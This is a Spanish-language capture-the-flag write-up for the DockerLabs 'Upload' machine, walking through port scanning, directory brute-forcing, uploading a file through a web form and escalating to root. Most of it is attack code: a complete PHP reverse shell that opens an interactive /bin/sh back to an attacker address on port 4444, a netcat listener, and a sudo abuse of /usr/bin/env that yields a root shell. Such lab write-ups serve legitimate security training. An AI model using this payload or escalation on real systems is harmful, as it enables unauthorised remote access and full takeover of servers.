# 🕵️ Writeup — *Upload* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:** `80/tcp (HTTP)`.

---

## 2) Enumeración
Al acceder a `http://172.17.0.2/` se observa un **formulario de subida de archivos**.  
Se utiliza **Gobuster** para localizar la carpeta de subida:
```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```
**Resultado:** se identifica `/uploads`.

---

## 3) Acceso inicial
Se crea y sube `payload.php` vía el formulario. Luego se ejecuta desde `/uploads`.

**Listener en el atacante**
```bash
nc -lvnp 4444
```

**payload.php**
```php
<?php
set_time_limit (0);
$VERSION = "1.0";

// Cambiar IP y puerto aquí:
$ip = '172.17.0.1';  // IP de tu host atacante
$port = 4444;        // Puerto que usarás en tu listener (ej. nc -nlvp 4444)

$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
$daemon = 0;
$debug = 0;

// Fork para daemonizar (opcional)
if (function_exists('pcntl_fork')) {
	$pid = pcntl_fork();
	if ($pid == -1) exit(1);
	if ($pid) exit(0);
	if (posix_setsid() == -1) exit(1);
	$daemon = 1;
}
chdir("/");
umask(0);

// Abrir socket de conexión
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if (!$sock) exit(1);

// Spawnear shell
$descriptorspec = array(
   0 => array("pipe", "r"),
   1 => array("pipe", "w"),
   2 => array("pipe", "w")
);

$process = proc_open($shell, $descriptorspec, $pipes);
if (!is_resource($process)) exit(1);

stream_set_blocking($pipes[0], 0);
stream_set_blocking($pipes[1], 0);
stream_set_blocking($pipes[2], 0);
stream_set_blocking($sock, 0);

while (1) {
	if (feof($sock) || feof($pipes[1])) break;

	$read_a = array($sock, $pipes[1], $pipes[2]);
	$num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);

	if (in_array($sock, $read_a)) {
		$input = fread($sock, $chunk_size);
		fwrite($pipes[0], $input);
	}
	if (in_array($pipes[1], $read_a)) {
		$input = fread($pipes[1], $chunk_size);
		fwrite($sock, $input);
	}
	if (in_array($pipes[2], $read_a)) {
		$input = fread($pipes[2], $chunk_size);
		fwrite($sock, $input);
	}
}

fclose($sock);
fclose($pipes[0]);
fclose($pipes[1]);
fclose($pipes[2]);
proc_close($process);

function printit ($string) {
	global $daemon;
	if (!$daemon) print "$string\n";
}
?>
```

Ejecutar en el navegador:
```
http://172.17.0.2/uploads/payload.php
```

---

## 4) Privilegios
Dentro de la máquina:
```bash
whoami
id
sudo -l
```
**Salida relevante:**
```
User www-data may run the following commands on c24d94432814:
    (root) NOPASSWD: /usr/bin/env
```

---

## 5) Escalada
```bash
sudo /usr/bin/env /bin/bash -p
```

---

## 6) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
